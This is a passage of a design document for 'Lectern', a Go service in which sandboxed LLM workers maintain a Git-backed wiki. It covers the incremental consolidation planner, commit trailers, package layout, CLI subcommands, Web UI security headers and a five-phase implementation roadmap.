Replaces monolithic corpus-wide LLM sessions (which hit context/timeout walls past ~100–200 pages and produce unmergeable multi-topic PRs) with a deterministic Go planner running daily:

1. **Incremental scope:** Computes `changed_pages` from `git diff --name-only <last_consolidation_sha>..HEAD` plus their 1-hop graph neighbors from `index.db`.
2. **Bounded micro-jobs (2–4 pages each):** Enqueues independent, narrowly scoped jobs:
   * `consolidate_contradictions`: Checks pairs/clusters touching `changed_pages` (+ optional MinHash/vector neighbors post-M5) for conflicting claims; annotates `status: disputed` with `raw/` citations rather than deleting either claim.
   * `consolidate_split`: One job per page exceeding `350` lines.
   * `consolidate_redlinks`: Batches of up to 5 related unresolved `wiki/` red links (`resolved = 0`).
   * `consolidate_orphans`: Batches of up to 4 orphan pages (0 inbound links).
3. Each micro-job passes Tier 1 and Tier A/B/C independently; one escalated PR never blocks unrelated maintenance. Create a `consolidation_batches` row (`base_sha`, `target_sha`, `status: 'running'`) linking all spawned micro-jobs via `jobs.batch_id` with **deterministic content-addressed `idempotency_key`s** (e.g., `consolidate_split:<path>:<file_sha256>`, `consolidate_contradictions:<sorted_paths>:<file_sha256s>`) so unchanged targets with an existing succeeded or open-PR job are never re-enqueued.
4. **Cursor advancement & quarantine (no stall or duplicate storm):** Treat `'committed'`, `'merged'`, `'rejected'`, **and `'awaiting_human'`** (handed off to a tracked PR) as batch-complete so an open Tier C PR never freezes nightly consolidation. Quarantine repeatedly failing targets after `max_batch_retries` (default `3`), log a warning event, mark the batch `'completed_with_quarantine'`, and advance `sync_state.last_consolidation_sha` to `target_sha`.

### Structured Git Commit Trailers

```text
wiki: synthesize postgres MVCC vacuum trade-offs

Submitted-By: owner
Provider: oauth:https://claude.ai/oauth/mcp-client.json
Auth-Method: oauth2
Trust-Level: external_untrusted
Change-Id: 019b7012-4a8e-7c33-9f02-1c84d62e91ab
Worker-Model: configured-harness/default
Review-Tier: B
```

---

## 9. Go Codebase Layout, CLI & Hardened Web Control Plane

### Package Layout

```text
lectern/
├── cmd/lectern/main.go               # Single binary entrypoint
├── internal/
│   ├── config/                    # Env/YAML config loader & strict validation
│   ├── auth/                      # Upstream OIDC, sessions, CSRF, PATs, worker tokens
│   ├── oauth/                     # Embedded OAuth 2.1 AS (CIMD/DCR/static/PKCE/JWT) behind TokenVerifier
│   ├── mcp/
│   │   ├── public/                # /mcp Streamable HTTP + Resources + 9 tools + SSE keepalives
│   │   └── worker/                # /worker/mcp Streamable HTTP + role-gated tools + worktree overlay
│   ├── web/                       # Server-rendered Go html/template + strict-CSP static JS/CSS
│   ├── adopt/                     # Existing Lectern repo adoption, safety auditing, blob verify & state seeding
│   ├── gitops/                    # git CLI wrapper (worktrees, 3-way merge, origin-scoped HTTPS auth, trailers)
│   ├── markdown/                  # goldmark AST, frontmatter canonicalizer, T1 rules, inline span scanner
│   ├── index/                     # index.db external-content FTS5, incremental diff, deterministic index/log gen
│   ├── state/                     # state.db pools, jobs, PATs, OAuth state, sync cursors
│   ├── blobs/                     # Streaming upload endpoint, MIME allowlist, quota checks, ref-counted GC
│   ├── worker/                    # Worker poller, isolated HOME harness runner, sandbox cleanup
│   └── github/                    # GitHub REST client: PR lifecycle, numeric-ID polling, revision caps
├── docs/
│   └── architecture.md
└── deploy/                        # Environment-specific templates
```

### Single Binary Subcommands

| Subcommand | Purpose |
| :--- | :--- |
| `lectern init [--repo <dir>] [--branch <name>]` | Initializes a new canonical Lectern Git repository (`schema/`, `raw/`, `wiki/`). |
| `lectern adopt --data-dir <dir> (--from <url\|path> \| --in-place) [--branch <name>] [--git-token <tok>] [--blobs-from <dir>] [--consolidation-baseline head\|full] [--scaffold-missing [--push]] [--allow-t1-errors] [--timeout <dur>] [--json]` | Adopts an existing Lectern Git repository with full history, audits `.git/config`, `.git/hooks`, and tracked index modes (`120000`/`160000`) before rename, imports & SHA-256-verifies archival blobs, runs full Tier 1 preflight, rebuilds `index.db`, and non-destructively seeds/advances `state.db` sync cursors (`LECTERN_GIT_TOKEN` / `LECTERN_GITHUB_TOKEN`, `LECTERN_GIT_BRANCH`). |
| `lectern serve` | Starts `:8080` (public MCP, `/api/v1/blobs`, Web UI, OAuth/OIDC), `:8081` (TLS worker API + MCP), scheduler (consolidation planner, PR poller, blob GC). Supports `--git-branch` / `LECTERN_GIT_BRANCH` and `--git-token` / `LECTERN_GIT_TOKEN` (origin-scoped child-env `GIT_CONFIG_*` HTTPS auth; never written to `.git/config`). |
| `lectern worker` | Runs on isolated worker host: polls `:8081` and spawns the sandboxed agent harness for leased semantic, conflict, review, and consolidation jobs (never runs Git or fast-path merges). |
| `lectern ingest <path> [--title ...] [--uri ...] [--self-authored]` | Local CLI ingestion helper: extracts text locally, streams optional archival binary via `POST /api/v1/blobs`, and submits `wiki_submit_source` via PAT. |
| `lectern reindex [--full]` | Rebuilds or catches up `index.db` from `repo/`. |
| `lectern validate [--path ...]` | Runs Tier 1 validator standalone (usable in CI or pre-commit hooks). |
| `lectern consolidate [--force\|--list\|--unquarantine <key>]` | Runs incremental consolidation planning, lists batches & quarantined targets, or clears quarantine state. |
| `lectern gc-blobs [--dry-run]` | Sweeps unreferenced expired blobs from `blobs/sha256/`. |
| `lectern backup --out <path>` | Writes a `0600` online `VACUUM INTO` snapshot of `state.db` verified with `PRAGMA integrity_check`. |
| `lectern token create\|list\|revoke` | Manages scoped PATs with explicit `trust_level`. |
| `lectern oauth-client add\|list\|remove` | Manages pre-registered OAuth 2.1 clients. |
| `lectern review list\|diff\|revise\|approve\|reject` | CLI mirror of Web UI Tier C review actions, including local `pr_revision` requests (`-m`/`--comment`, bounded `--comment-file`, `--path`, `--line`). Auto-detects checked-out branch in local mode or honors `--git-branch` / `LECTERN_GIT_BRANCH` and `--git-token` / `LECTERN_GIT_TOKEN`. |

### Web UI Security & Scope

Server-rendered Go templates + embedded static CSS/JS assets (zero external JS frameworks, zero CDN, zero inline scripts/styles):
* **Wiki Browser:** Markdown rendered strictly without `html.WithUnsafe()`, passed through `bluemonday` allowlist sanitization (blocking `javascript:`/`data:` URIs and external image embeds), served with strict `Content-Security-Policy` headers (`default-src 'self'; img-src 'self'; script-src 'self'; style-src 'self'; object-src 'none'; frame-ancestors 'none'; base-uri 'self'`).
* **Control Plane Views:** Upstream OIDC login, `/oauth/consent`, PAT & OAuth client management (including per-client `trust_level` controls), live worker queue & `/admin/jobs/{id}` event logs, manual consolidation trigger (M5), and Tier C review dashboard (`/reviews/{id}`) displaying `T1Diagnostics`, `PRComments`, revision request form (`POST /reviews/{id}/revise`), optional GitHub PR links, and Approve/Reject controls.

---

## 10. Phased Implementation Roadmap

| Phase | Deliverable | Exit Criteria |
| :--- | :--- | :--- |
| **M1: Core Engine & Index** | Repo skeleton, `schema/SCHEMA.md` + `policy.yaml`, `wiki/hubs/` + `wiki/indices/hubs.md`, `internal/markdown` (frontmatter canonicalizer, T1 rules incl. read-only `raw/**`, `T1-DELETE`, image/ref-link bans, mask-based CommonMark/GFM span scanner), `index.db` (writer-first bootstrap, `mode=ro` reader pool, external-content FTS5 + triggers, `ON CONFLICT DO UPDATE` child refresh, unified `normAlias()`, `links` ordinal PK, sanitized tiered search), single-commit deterministic `index.md`/`indices/`/`logs/` generators, 4-step `gitops`, `lectern reindex` / `validate`. | Tests verify `DELETE`/`UPDATE`/`snippet()` on FTS5, `DO UPDATE` preserving `pages.id`, duplicate-target `links` rows, GFM table-cell + `#fragment` span rewrites, cross-subdir `normAlias()` collisions, and `wiki/hubs/` validation. |
| **M2: Public MCP, Blobs & Worker Loop** | `state.db` (`FULL` sync + dual pools + scoped idempotency + `phase`/`t1_retries`/`review_attempts`), PATs with `trust_level`, streaming `POST /api/v1/blobs` (dedup `mtime` touch), `lectern ingest` CLI, `/mcp` (stateless mode, `Origin` check, `idx_jobs_status`-bounded `include_pending`, required `content_markdown`/`claims_markdown` with server-materialized `raw/` & `effective_trust`), in-process `owner_trusted` `patch_page` fast path, TLS `:8081` (`GetCertificate` hot reload) + `/internal/jobs/*` control plane (`claim`/`heartbeat`/`complete`/`fail`, `max_concurrent_mutators = 1`) + `/worker/mcp` (100% read-only `raw/**`, `worktree_edit_file`, `worktree_update_frontmatter`, overlay), isolated `lectern worker`. | `lectern ingest` submits text + streaming blob; `lectern-server` materializes `raw/`; in-place `retry_t1` fixes diagnostics without wiping worktree; `owner_trusted` clean patch commits synchronously; `commit_ready` push retry avoids re-running LLMs. |
| **M3: Tier B/C, Trust Classifier & GitHub Sync** | `effective_trust = min(actor, source, source_refs)` enforcing Tier B on all `external_untrusted` jobs (incl. `wiki/sources/`), external-patch Tier B enforcement, verified split/merge `worktree_delete_file` (`T1-DELETE`), phase-aware `review_queued`/`review_leased` preserving worktrees, fresh-context read-only reviewer, rebase conflict `base_commit` advancement + startup reaper, GitHub PR creation/polling (numeric `user.id` filter, integer cursors, revision cap, post-PR `Generated-Sync: true` commit), `lectern review` CLI. | `external_untrusted` ingest/proposal (even from owner PAT) triggers Tier B; crashed `review_leased` worker preserves worktree; rebase conflict advances `base_commit`; merged PR triggers `Generated-Sync: true`; bot comments are ignored. |
| **M4: Web UI, OIDC & Embedded OAuth 2.1** | Hardened Web UI (XSS sanitizer + CSP), upstream OIDC login with `oidc_transactions` + `__Host-wiki_oidc_tx` binding, embedded OAuth 2.1 AS (RFC 9728/8414 incl. `client_id_metadata_document_supported: true`, RFC 8707/9207, PKCE `S256`, `oauth_signing_key.pem` `0600` ES256/EdDSA `15m` JWTs with `jti`/`gid`/`cid` in-memory revocation cache, CIMD redirect ban + post-DNS IP SSRF guard, DCR default `disabled` + `1h` purge, pre-auth rate limiters, static clients, refresh `aud` fallback), hourly `state.db` TTL GC. | CIMD clients discover `client_id_metadata_document_supported: true`; OIDC login bridge rejects unbound callbacks; revoking a refresh family/`client_id` rejects live 15m JWTs immediately; hourly GC purges expired auth rows. |
| **M5: Incremental Consolidation & Blob GC** | Daily deterministic Go consolidation planner (`consolidation_batches` treating `awaiting_human` as batch-complete, content-addressed `idempotency_key`s, quarantine after `max_batch_retries`, 2–4 page micro-jobs, incremental 1-hop contradiction scan), `gc-blobs` sweep + quota checks, per-grant rate limiting, backup pre-hooks (`sqlite3 .backup`). | Open Tier C PR never stalls `last_consolidation_sha`; partial failures do not duplicate succeeded micro-jobs; blob GC sweeps expired unreferenced files without touching re-uploaded/active jobs; restore drill rebuilds `index.db` cleanly. |
| **Post-M5: Optional Future Work** | Derived `sqlite-vec` embeddings or MinHash LSH signatures in `index.db` (updated incrementally on commit); optional external OAuth 2.1 IdP adapter (JWKS `TokenVerifier`). | Hybrid semantic + BM25 search in `wiki_search` and `O(log N)` near-duplicate candidate generation with zero non-Markdown files added to Git; optional external IdP drop-in without modifying `/mcp` handlers. |
